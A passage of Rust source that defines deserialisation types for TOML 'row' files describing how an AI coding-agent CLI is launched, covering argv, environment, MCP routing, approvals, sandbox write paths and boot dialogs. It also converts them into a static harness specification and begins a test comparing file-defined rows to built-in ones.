            ArgDto::UnlessRepoMcpApproved(l) => Arg::UnlessRepoMcpApproved(leak(l)),
            ArgDto::FromRelease(l, floor) => Arg::FromRelease(leak(l), floor),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct EnvDto {
    pub key: String,
    pub val: ValDto,
    pub when: WhenDto,
}

impl EnvDto {
    fn env(self) -> Env {
        Env {
            key: leak(self.key),
            val: self.val.val(),
            when: self.when.when(),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ValDto {
    Lit(String),
    Field(FieldDto),
    Under(String),
}

impl ValDto {
    fn val(self) -> Val {
        match self {
            ValDto::Lit(l) => Val::Lit(leak(l)),
            ValDto::Field(f) => Val::Field(f.field()),
            ValDto::Under(u) => Val::Under(leak(u)),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum WhenDto {
    Always,
    Overlay,
    Endpoint,
    Untrusted,
    Present(FieldDto),
}

impl WhenDto {
    fn when(self) -> When {
        match self {
            WhenDto::Always => When::Always,
            WhenDto::Overlay => When::Overlay,
            WhenDto::Endpoint => When::Endpoint,
            WhenDto::Untrusted => When::Untrusted,
            WhenDto::Present(f) => When::Present(f.field()),
        }
    }
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ToolSpellingDto {
    McpDoubleUnderscore,
    ServerUnderscoreTool,
    ServerHyphenTool,
    McpDotted,
    ServerDoubleUnderscoreTool,
    ServerSlashTool,
    ServerColonTool,
}

impl ToolSpellingDto {
    fn spelling(self) -> ToolSpelling {
        match self {
            ToolSpellingDto::McpDoubleUnderscore => ToolSpelling::McpDoubleUnderscore,
            ToolSpellingDto::ServerUnderscoreTool => ToolSpelling::ServerUnderscoreTool,
            ToolSpellingDto::ServerHyphenTool => ToolSpelling::ServerHyphenTool,
            ToolSpellingDto::McpDotted => ToolSpelling::McpDotted,
            ToolSpellingDto::ServerDoubleUnderscoreTool => ToolSpelling::ServerDoubleUnderscoreTool,
            ToolSpellingDto::ServerSlashTool => ToolSpelling::ServerSlashTool,
            ToolSpellingDto::ServerColonTool => ToolSpelling::ServerColonTool,
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct McpRoutesDto {
    pub canned: McpRouteDto,
    pub live: McpRouteDto,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum McpRouteDto {
    Document,
    Environment(String),
    Argv(String),
}

impl McpRouteDto {
    fn route(self) -> McpRoute {
        match self {
            McpRouteDto::Document => McpRoute::Document,
            McpRouteDto::Environment(k) => McpRoute::Environment(leak(k)),
            McpRouteDto::Argv(k) => McpRoute::Argv(leak(k)),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum DeclarationDto {
    ArgvDocument {
        flag: String,
        file: String,
        #[serde(default)]
        prefix: String,
        body: BodyDto,
        #[serde(default)]
        always: bool,
    },
    EnvDocument {
        key: String,
        file: String,
        body: BodyDto,
    },
    EnvInline {
        key: String,
        body: BodyDto,
    },
    ArgvInline {
        flag: String,
        key: String,
        body: BodyDto,
    },
    ArgvRoot {
        flag: String,
        root: String,
        file: String,
        body: BodyDto,
    },
    EnvDir {
        key: String,
        dir: String,
    },
}

impl DeclarationDto {
    fn declaration(self) -> LiveDeclaration {
        match self {
            DeclarationDto::ArgvDocument {
                flag,
                file,
                prefix,
                body,
                always,
            } => LiveDeclaration::ArgvDocument {
                flag: leak(flag),
                file: leak(file),
                prefix: leak(prefix),
                body: body.body(),
                always,
            },
            DeclarationDto::EnvDocument { key, file, body } => LiveDeclaration::EnvDocument {
                key: leak(key),
                file: leak(file),
                body: body.body(),
            },
            DeclarationDto::EnvInline { key, body } => LiveDeclaration::EnvInline {
                key: leak(key),
                body: body.body(),
            },
            DeclarationDto::ArgvInline { flag, key, body } => LiveDeclaration::ArgvInline {
                flag: leak(flag),
                key: leak(key),
                body: body.body(),
            },
            DeclarationDto::ArgvRoot {
                flag,
                root,
                file,
                body,
            } => LiveDeclaration::ArgvRoot {
                flag: leak(flag),
                root: leak(root),
                file: leak(file),
                body: body.body(),
            },
            DeclarationDto::EnvDir { key, dir } => LiveDeclaration::EnvDir {
                key: leak(key),
                dir: leak(dir),
            },
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum BodyDto {
    McpServers(McpServersDto),
    CommandLine(CommandLineDto),
}

impl BodyDto {
    fn body(self) -> Body {
        match self {
            BodyDto::McpServers(m) => Body::McpServers(m.servers()),
            BodyDto::CommandLine(c) => Body::CommandLine(CommandLine {
                head: leak(c.head),
                split_on_whitespace: c.split_on_whitespace,
            }),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct McpServersDto {
    #[serde(default)]
    pub typed: bool,
    #[serde(default)]
    pub nested: Option<String>,
    #[serde(default)]
    pub tools: Vec<String>,
    #[serde(default)]
    pub pretty: bool,
}

impl McpServersDto {
    fn servers(self) -> McpServers {
        McpServers {
            typed: self.typed,
            nested: leak_opt(self.nested),
            tools: leak_strs(self.tools),
            pretty: self.pretty,
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct CommandLineDto {
    pub head: String,
    pub split_on_whitespace: bool,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ConfigFileDto {
    pub path: String,
    pub modes: ModesDto,
    pub base: String,
    #[serde(default)]
    pub servers: Option<McpServersDto>,
    /// The key the servers go under; `mcpServers` where unstated.
    #[serde(default)]
    pub servers_key: Option<String>,
    /// Dotted boolean keys that stop the harness borrowing another's login.
    #[serde(default)]
    pub borrowed_login: Vec<(String, bool)>,
    #[serde(default)]
    pub pretty: bool,
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ModesDto {
    All,
    Overlay,
    Canned,
    Endpoint,
    Inherited,
}

impl ModesDto {
    fn modes(self) -> Modes {
        match self {
            ModesDto::All => Modes::All,
            ModesDto::Overlay => Modes::Overlay,
            ModesDto::Canned => Modes::Canned,
            ModesDto::Endpoint => Modes::Endpoint,
            ModesDto::Inherited => Modes::Inherited,
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct LoginEnvDto {
    #[serde(default)]
    pub login: Vec<EnvGrantDto>,
    pub any_provider: bool,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct EnvGrantDto {
    pub pattern: String,
    #[serde(default)]
    pub when_set: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct TokenCarriersDto {
    pub canned: TokenCarrierDto,
    pub live: TokenCarrierDto,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum TokenCarrierDto {
    InheritedEnv(String),
    ForwardedEnv(String),
    DeclaredFile(String),
}

impl TokenCarrierDto {
    fn carrier(self) -> TokenCarrier {
        match self {
            TokenCarrierDto::InheritedEnv(note) => TokenCarrier::InheritedEnv { note: leak(note) },
            TokenCarrierDto::ForwardedEnv(note) => TokenCarrier::ForwardedEnv { note: leak(note) },
            TokenCarrierDto::DeclaredFile(note) => TokenCarrier::DeclaredFile { note: leak(note) },
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ConstraintDto {
    Allowed {
        prefix: String,
    },
    Mode {
        prefix: String,
        default: String,
        #[serde(default)]
        allowed: Option<String>,
    },
    Fixed {
        prefix: String,
        value: String,
    },
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ResumeDto {
    Flag(String),
    FlagEq(String),
    Subcommand(String),
    FlagOnceReplied(String),
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum UpdatePolicyDto {
    Env {
        key: String,
        value: String,
        note: String,
    },
    Pair {
        key: String,
        value: String,
        note: String,
    },
    Document {
        keys: Vec<(String, bool)>,
        note: String,
    },
    Never(String),
    None(String),
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum BootDto {
    Measured { cpu_ms: u64, note: String },
    Unmeasured(String),
}

#[derive(Debug, Deserialize, Default)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum PushDto {
    #[default]
    McpLog,
    None,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ApprovalDto {
    AllowedToolsArg {
        flag: String,
        note: String,
    },
    DeclarationKey {
        key: String,
        #[serde(default)]
        contest: Option<String>,
        note: String,
    },
    CliFlag {
        flag: String,
        scope: String,
        note: String,
    },
    EnvVar {
        key: String,
        value: String,
        scope: String,
        note: String,
    },
    OperatorAllowlist {
        file: String,
        pointer: String,
        rule: String,
        note: String,
    },
    ApproveAll(String),
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ReadOnlyDto {
    ToolsAxis {
        verified: bool,
        note: String,
    },
    Pair {
        key: String,
        value: String,
        note: String,
    },
    EnvVar {
        key: String,
        value: String,
        note: String,
    },
    ScopeOnly(String),
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DeliveriesDto {
    pub headless: TurnDeliveryDto,
    pub interactive: TurnDeliveryDto,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum TurnDeliveryDto {
    Continuation(String),
    TerminalPaste {
        idle_quiet_ms: u32,
        boot: BootSignalDto,
        submit: String,
        submit_delay_ms: u16,
        note: String,
    },
    None(String),
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum BootSignalDto {
    FirstDraw,
    WindowTitle,
}

impl TurnDeliveryDto {
    fn delivery(self) -> TurnDelivery {
        match self {
            TurnDeliveryDto::Continuation(note) => TurnDelivery::Continuation { note: leak(note) },
            TurnDeliveryDto::TerminalPaste {
                idle_quiet_ms,
                boot,
                submit,
                submit_delay_ms,
                note,
            } => TurnDelivery::TerminalPaste {
                idle: IdleSignal::OutputQuiet { ms: idle_quiet_ms },
                boot: match boot {
                    BootSignalDto::FirstDraw => BootSignal::FirstDraw,
                    BootSignalDto::WindowTitle => BootSignal::WindowTitle,
                },
                submit: leak(submit).as_bytes(),
                submit_delay_ms,
                note: leak(note),
            },
            TurnDeliveryDto::None(note) => TurnDelivery::None { note: leak(note) },
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AbortsDto {
    pub headless: AbortVerbDto,
    pub interactive: AbortVerbDto,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum AbortVerbDto {
    Keys {
        keys: Vec<String>,
        gap_ms: u16,
        grace_ms: u32,
        note: String,
    },
    None(String),
}

impl AbortVerbDto {
    fn verb(self) -> AbortVerb {
        match self {
            AbortVerbDto::Keys {
                keys,
                gap_ms,
                grace_ms,
                note,
            } => AbortVerb::Keys {
                keys: leak_all(keys.into_iter().map(|k| leak(k).as_bytes()).collect()),
                gap_ms,
                grace_ms,
                note: leak(note),
            },
            AbortVerbDto::None(note) => AbortVerb::None { note: leak(note) },
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct BootDialogsDto {
    #[serde(default)]
    pub dialogs: Vec<BootDialogDto>,
    #[serde(default)]
    pub asks: Vec<AskDto>,
    pub remembers: RemembersDto,
    pub note: String,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct BootDialogDto {
    pub needle: String,
    pub action: String,
    pub answer: DialogAnswerDto,
    pub note: String,
}

impl BootDialogDto {
    fn dialog(self) -> BootDialog {
        BootDialog {
            needle: leak(self.needle),
            action: leak(self.action),
            answer: match self.answer {
                DialogAnswerDto::Keys(k) => DialogAnswer::Keys(leak(k).as_bytes()),
                DialogAnswerDto::Setup(k) => DialogAnswer::Setup(leak(k).as_bytes()),
                DialogAnswerDto::Decline(k) => DialogAnswer::Decline(leak(k).as_bytes()),
                DialogAnswerDto::Hold => DialogAnswer::Hold,
            },
            note: leak(self.note),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AskDto {
    pub header: String,
    pub footer: String,
    pub option: String,
    pub action: String,
    pub note: String,
}

impl AskDto {
    fn ask(self) -> Ask {
        Ask {
            header: leak(self.header),
            footer: leak(self.footer),
            option: leak(self.option),
            action: leak(self.action),
            note: leak(self.note),
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum DialogAnswerDto {
    Keys(String),
    Setup(String),
    Decline(String),
    Hold,
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum RemembersDto {
    Nothing,
    CannedHome,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WireRecipeDto {
    pub wire: Wire,
    #[serde(default)]
    pub env: Vec<(String, String)>,
    pub keys: Vec<KeyRecipeDto>,
    pub note: String,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum KeyRecipeDto {
    /// [`spec::BEARER_BY_OVERLAY`]: the row's own overlay sends the key as a bearer token.
    BearerByOverlay,
    Header {
        header: KeyHeaderDto,
        env: Vec<EnvDto>,
        note: String,
    },
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum KeyHeaderDto {
    Bearer,
    XApiKey,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct ProfileDto {
    pub env: String,
    #[serde(default)]
    pub clear: Vec<String>,
    pub status: ProfileStatusDto,
    #[serde(default)]
    pub login_hint: String,
    pub home_default: String,
    #[serde(default)]
    pub shared: Vec<String>,
    pub note: String,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ProfileStatusDto {
    JsonBool { argv: Vec<String>, key: String },
    TextAbsent { argv: Vec<String>, text: String },
    FileExists(String),
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RequirementDto {
    pub modes: ModesDto,
    pub need: NeedDto,
    pub why: String,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum NeedDto {
    BaseUrl,
    Model,
    ApiKey,
    ModelOtherThan(String),
    NoRecipe,
    PathAbsent(String),
    EnvUnset(String),
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum AxesDto {
    Split,
    Mode {
        mode: String,
        when_any: Vec<String>,
        #[serde(default)]
        by_name: Vec<String>,
    },
    OneList {
        #[serde(default)]
        refuse_empty: Option<String>,
    },
}

#[derive(Debug, Deserialize, Default)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ModelFormDto {
    #[default]
    AsGiven,
    OmitUnderCanned,
}

#[derive(Debug, Deserialize, Default)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ReadinessDto {
    #[default]
    Ungated,
    Marker {
        prompt: String,
        marker: String,
    },
}

/// Capabilities are measured per surface; a row file claims none (§3.3's static set applies).
#[derive(Debug, Deserialize, Default)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum AdvertisedDto {
    #[default]
    None,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ContainmentDto {
    ToolsOnly,
    HarnessSandbox { verify: Vec<String> },
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum OsSandboxDto {
    Wrap { writes: Vec<WritePathDto> },
    Unsupported(String),
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum WritePathDto {
    Home(String),
    HomeProject(String),
    TmpUserProject(String),
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReadOnlyModeDto {
    pub flags: Vec<String>,
    pub values: Vec<String>,
}

impl RowDto {
    /// **The row as a [`HarnessSpec`]**, leaked for the process's life, under `harness`. The
    /// faults are the ones only the file's form can have — an unknown built-in grammar, a kind
    /// this schema has no row for; everything else is [`crate::sweep::validate`]'s.
    pub fn into_spec(self, harness: Harness) -> Result<&'static HarnessSpec, Vec<String>> {
        let mut faults = Vec::new();
        if self.kind != Kind::Cli {
            faults.push("kind: only `cli` rows load from a file in this schema".to_string());
        }
        let stream = match self.stream.strip_prefix("builtin:") {
            Some(name) => Harness::ALL
                .into_iter()
                .find(|h| h.as_str() == name || h.cli_name() == name)
                .and_then(|h| crate::adapter::harness_spec(h).stream),
            None => None,
        };
        if stream.is_none() {
            faults.push(format!(
                "stream: {:?} names no built-in row's grammar (`builtin:<row>`)",
                self.stream
            ));
        }
        if !faults.is_empty() {
            return Err(faults);
        }
        let SurfacesDto::LaunchOnly = self.surfaces;
        let spec = HarnessSpec {
            login_env: LoginEnv {
                login: leak_all(
                    self.login_env
                        .login
                        .into_iter()
                        .map(|g| EnvGrant {
                            pattern: leak(g.pattern),
                            when_set: leak_opt(g.when_set),
                        })
                        .collect(),
                ),
                any_provider: self.login_env.any_provider,
            },
            harness,
            surfaces: Surfaces::LaunchOnly,
            program: Some(leak(self.program)),
            vendor: leak_opt(self.vendor),
            verified: leak_strs(self.version.verified),
            argv: leak_all(self.argv.into_iter().map(ArgDto::arg).collect()),
            pane: self
                .pane
                .map(|p| leak_all(p.into_iter().map(ArgDto::arg).collect())),
            env: leak_all(self.env.into_iter().map(EnvDto::env).collect()),
            stream,
            tool_names: leak_all(
                self.tools
                    .into_iter()
                    .map(|(v, n)| (leak(v), leak(n)))
                    .collect(),
            ),
            read_granted_by: leak_strs(self.read_granted_by),
            spelling: Spelling::Fixed(self.spelling.spelling()),
            mcp: McpRoutes {
                canned: self.mcp.canned.route(),
                live: self.mcp.live.route(),
            },
            live_declaration: self.declaration.map(DeclarationDto::declaration),
            token: TokenCarriers {
                canned: self.token.canned.carrier(),
                live: self.token.live.carrier(),
            },
            constraint: match self.constraint {
                ConstraintDto::Allowed { prefix } => Constraint::Allowed {
                    prefix: leak(prefix),
                },
                ConstraintDto::Mode {
                    prefix,
                    default,
                    allowed,
                } => Constraint::Mode {
                    prefix: leak(prefix),
                    default: leak(default),
                    allowed: leak_opt(allowed),
                },
                ConstraintDto::Fixed { prefix, value } => Constraint::Fixed {
                    prefix: leak(prefix),
                    value: leak(value),
                },
            },
            prompt_specials: leak_all(self.prompt_specials),
            resume: self.resume.map(|r| match r {
                ResumeDto::Flag(f) => Resume::Flag(leak(f)),
                ResumeDto::FlagEq(f) => Resume::FlagEq(leak(f)),
                ResumeDto::Subcommand(f) => Resume::Subcommand(leak(f)),
                ResumeDto::FlagOnceReplied(f) => Resume::FlagOnceReplied(leak(f)),
            }),
            updates: match self.updates {
                UpdatePolicyDto::Env { key, value, note } => UpdatePolicy::Env {
                    key: leak(key),
                    value: leak(value),
                    note: leak(note),
                },
                UpdatePolicyDto::Pair { key, value, note } => UpdatePolicy::Pair {
                    key: leak(key),
                    value: leak(value),
                    note: leak(note),
                },
                UpdatePolicyDto::Document { keys, note } => UpdatePolicy::Document {
                    keys: leak_all(keys.into_iter().map(|(k, b)| (leak(k), b)).collect()),
                    note: leak(note),
                },
                UpdatePolicyDto::Never(note) => UpdatePolicy::Never { note: leak(note) },
                UpdatePolicyDto::None(note) => UpdatePolicy::None { note: leak(note) },
            },
            boot: match self.boot {
                BootDto::Measured { cpu_ms, note } => Boot::Measured {
                    cpu: std::time::Duration::from_millis(cpu_ms),
                    note: leak(note),
                },
                BootDto::Unmeasured(note) => Boot::Unmeasured { note: leak(note) },
            },
            push: match self.push {
                PushDto::McpLog => Push::McpLog,
                PushDto::None => Push::None,
            },
            approval: match self.approval {
                ApprovalDto::AllowedToolsArg { flag, note } => Approval::AllowedToolsArg {
                    flag: leak(flag),
                    note: leak(note),
                },
                ApprovalDto::DeclarationKey { key, contest, note } => Approval::DeclarationKey {
                    key: leak(key),
                    contest: leak_opt(contest),
                    note: leak(note),
                },
                ApprovalDto::CliFlag { flag, scope, note } => Approval::CliFlag {
                    flag: leak(flag),
                    scope: leak(scope),
                    note: leak(note),
                },
                ApprovalDto::EnvVar {
                    key,
                    value,
                    scope,
                    note,
                } => Approval::EnvVar {
                    key: leak(key),
                    value: leak(value),
                    scope: leak(scope),
                    note: leak(note),
                },
                ApprovalDto::OperatorAllowlist {
                    file,
                    pointer,
                    rule,
                    note,
                } => Approval::OperatorAllowlist {
                    file: leak(file),
                    pointer: leak(pointer),
                    rule: leak(rule),
                    note: leak(note),
                },
                ApprovalDto::ApproveAll(note) => Approval::ApproveAll { note: leak(note) },
            },
            read_only: match self.read_only {
                ReadOnlyDto::ToolsAxis { verified, note } => ReadOnly::ToolsAxis {
                    verified,
                    note: leak(note),
                },
                ReadOnlyDto::Pair { key, value, note } => ReadOnly::Pair {
                    key: leak(key),
                    value: leak(value),
                    note: leak(note),
                },
                ReadOnlyDto::EnvVar { key, value, note } => ReadOnly::EnvVar {
                    key: leak(key),
                    value: leak(value),
                    note: leak(note),
                },
                ReadOnlyDto::ScopeOnly(note) => ReadOnly::ScopeOnly { note: leak(note) },
            },
            client_name: leak_opt(self.client_name),
            stderr_boilerplate: leak_strs(self.stderr_boilerplate),
            delivery: Deliveries {
                headless: self.delivery.headless.delivery(),
                interactive: self.delivery.interactive.delivery(),
            },
            abort: Aborts {
                headless: self.abort.headless.verb(),
                interactive: self.abort.interactive.verb(),
            },
            boot_dialogs: BootDialogs {
                dialogs: leak_all(
                    self.boot_dialogs
                        .dialogs
                        .into_iter()
                        .map(BootDialogDto::dialog)
                        .collect(),
                ),
                asks: leak_all(
                    self.boot_dialogs
                        .asks
                        .into_iter()
                        .map(AskDto::ask)
                        .collect(),
                ),
                remembers: match self.boot_dialogs.remembers {
                    RemembersDto::Nothing => Remembers::Nothing,
                    RemembersDto::CannedHome => Remembers::CannedHome,
                },
                note: leak(self.boot_dialogs.note),
            },
            wires: leak_all(
                self.wires
                    .into_iter()
                    .map(|w| WireRecipe {
                        wire: w.wire,
                        env: leak_all(w.env.into_iter().map(|(k, v)| (leak(k), leak(v))).collect()),
                        keys: leak_all(
                            w.keys
                                .into_iter()
                                .map(|k| match k {
                                    KeyRecipeDto::BearerByOverlay => spec::BEARER_BY_OVERLAY,
                                    KeyRecipeDto::Header { header, env, note } => KeyRecipe {
                                        header: match header {
                                            KeyHeaderDto::Bearer => KeyHeader::Bearer,
                                            KeyHeaderDto::XApiKey => KeyHeader::XApiKey,
                                        },
                                        env: leak_all(env.into_iter().map(EnvDto::env).collect()),
                                        note: leak(note),
                                    },
                                })
                                .collect(),
                        ),
                        note: leak(w.note),
                    })
                    .collect(),
            ),
            profile: self.profile.map(|p| ProfileCarrier {
                env: leak(p.env),
                clear: leak_strs(p.clear),
                status: match p.status {
                    ProfileStatusDto::JsonBool { argv, key } => Status::JsonBool {
                        argv: leak_strs(argv),
                        key: leak(key),
                    },
                    ProfileStatusDto::TextAbsent { argv, text } => Status::TextAbsent {
                        argv: leak_strs(argv),
                        text: leak(text),
                    },
                    ProfileStatusDto::FileExists(f) => Status::FileExists(leak(f)),
                },
                login_hint: leak(p.login_hint),
                home_default: leak(p.home_default),
                shared: leak_strs(p.shared),
                note: leak(p.note),
            }),
            note: leak(self.note),
            requires: leak_all(
                self.requires
                    .into_iter()
                    .map(|r| Requirement {
                        modes: r.modes.modes(),
                        need: match r.need {
                            NeedDto::BaseUrl => Need::BaseUrl,
                            NeedDto::Model => Need::Model,
                            NeedDto::ApiKey => Need::ApiKey,
                            NeedDto::ModelOtherThan(m) => Need::ModelOtherThan(leak(m)),
                            NeedDto::NoRecipe => Need::NoRecipe,
                            NeedDto::PathAbsent(p) => Need::PathAbsent(leak(p)),
                            NeedDto::EnvUnset(k) => Need::EnvUnset(leak(k)),
                        },
                        why: leak(r.why),
                    })
                    .collect(),
            ),
            // A hold is marion's own decision about a built-in, lifted by a measurement in this
            // repository; a row file is the operator's, and launches as its author wrote it.
            held: None,
            axes: match self.axes {
                AxesDto::Split => AxesRule::Split,
                AxesDto::Mode {
                    mode,
                    when_any,
                    by_name,
                } => AxesRule::Mode {
                    mode: leak(mode),
                    when_any: leak_strs(when_any),
                    by_name: leak_strs(by_name),
                },
                AxesDto::OneList { refuse_empty } => AxesRule::OneList {
                    refuse_empty: leak_opt(refuse_empty),
                },
            },
            files: leak_all(
                self.files
                    .into_iter()
                    .map(|f| ConfigFile {
                        path: leak(f.path),
                        modes: f.modes.modes(),
                        base: leak(f.base),
                        servers: f.servers.map(McpServersDto::servers),
                        servers_key: f.servers_key.map_or(spec::MCP_SERVERS_KEY, leak),
                        borrowed_login: leak_all(
                            f.borrowed_login
                                .into_iter()
                                .map(|(k, b)| (leak(k), b))
                                .collect(),
                        ),
                        pretty: f.pretty,
                    })
                    .collect(),
            ),
            overlay_documents: leak_all(
                self.overlay_documents
                    .into_iter()
                    .map(|(p, b)| (leak(p), leak(b)))
                    .collect(),
            ),
            repo_config: leak_all(self.repo_config.into_iter().map(leak).collect()),
            model: match self.model {
                ModelFormDto::AsGiven => ModelForm::AsGiven,
                ModelFormDto::OmitUnderCanned => ModelForm::OmitUnderCanned,
            },
            readiness: match self.readiness {
                ReadinessDto::Ungated => Readiness::Ungated,
                ReadinessDto::Marker { prompt, marker } => Readiness::Marker {
                    prompt: leak(prompt),
                    marker: leak(marker),
                },
            },
            // A row file drives its harness its own way on every release: no ACP agent is the
            // file's to name.
            headless_lane: crate::spec::HeadlessLane::Own,
            advertised: match self.advertised {
                AdvertisedDto::None => Advertised::NONE,
            },
            writes_without_grant: self.writes_without_grant,
            containment: match self.containment {
                ContainmentDto::ToolsOnly => ContainmentRule::ToolsOnly,
                ContainmentDto::HarnessSandbox { verify } => ContainmentRule::HarnessSandbox {
                    verify: leak_strs(verify),
                },
            },
            os_sandbox: match self.os_sandbox {
                OsSandboxDto::Wrap { writes } => OsSandboxRule::Wrap {
                    writes: leak_all(
                        writes
                            .into_iter()
                            .map(|w| match w {
                                WritePathDto::Home(p) => WritePath::Home(leak(p)),
                                WritePathDto::HomeProject(p) => WritePath::HomeProject(leak(p)),
                                WritePathDto::TmpUserProject(p) => {
                                    WritePath::TmpUserProject(leak(p))
                                }
                            })
                            .collect(),
                    ),
                },
                OsSandboxDto::Unsupported(why) => OsSandboxRule::Unsupported { why: leak(why) },
            },
            read_only_modes: leak_all(
                self.read_only_modes
                    .into_iter()
                    .map(|m| ReadOnlyMode {
                        flags: leak_strs(m.flags),
                        values: leak_strs(m.values),
                    })
                    .collect(),
            ),
        };
        Ok(Box::leak(Box::new(spec)))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::adapter::harness_spec;

    const QWEN_TWIN: &str = include_str!("../tests/fixtures/rows/qwen-twin.toml");
    const GOOSE_TWIN: &str = include_str!("../tests/fixtures/rows/goose-twin.toml");

    /// The account's home is an absolute path when this uid has a password entry; under one with
    /// none (`docker run --user N`) there is nothing to assert, and the resolver falls back to
    /// `$HOME`.
    #[test]
    fn the_account_home_is_read_from_the_password_database() {
        match account_home() {
            Some(home) => assert!(home.is_absolute(), "{home:?}"),
            None => {
                let home = |k: &str| (k == "HOME").then(|| "/fallback".to_string());
                assert_eq!(
                    conformance_state_from(home, None),
                    Some(PathBuf::from("/fallback/.local/state/marion"))
                );
            }
        }
    }

    /// `text` as a row file named `name`, the user's alone, in a scratch dir of its own.
    fn file(tag: &str, name: &str, text: &str) -> (marion_testsupport::Scratch, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let dir = marion_testsupport::scratch(tag);
        let path = dir.join(format!("{name}.toml"));
        std::fs::write(&path, text).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600)).unwrap();
        (dir, path)
    }

    /// The first line two long renderings differ on, for a failure a person can read.
    fn first_difference(a: &str, b: &str) -> String {
        a.lines()
            .zip(b.lines())
            .enumerate()
            .find(|(_, (x, y))| x != y)
            .map_or_else(
                || "(one is a prefix of the other)".into(),
                |(i, (x, y))| format!("line {i}:\n  file:     {x}\n  built-in: {y}"),
            )
    }

    /// **The TOML twins of qwen and goose are their built-in rows, byte for byte**: every field of
    /// the row a file builds — argv, env, declaration and its body, documents, token carriers,
    /// update policy, approval, delivery, notes — equals the built-in's, down to each note's text.
    /// Both built-ins are served by their data alone ([`crate::adapter::DataAdapter`]), so equal
    /// rows are equal launches.
    #[test]
    fn the_toml_twins_of_qwen_and_goose_are_their_built_in_rows_byte_for_byte() {
        for (name, text, built_in) in [
            ("qwen-twin", QWEN_TWIN, Harness::Qwen),
            ("goose-twin", GOOSE_TWIN, Harness::Goose),
        ] {
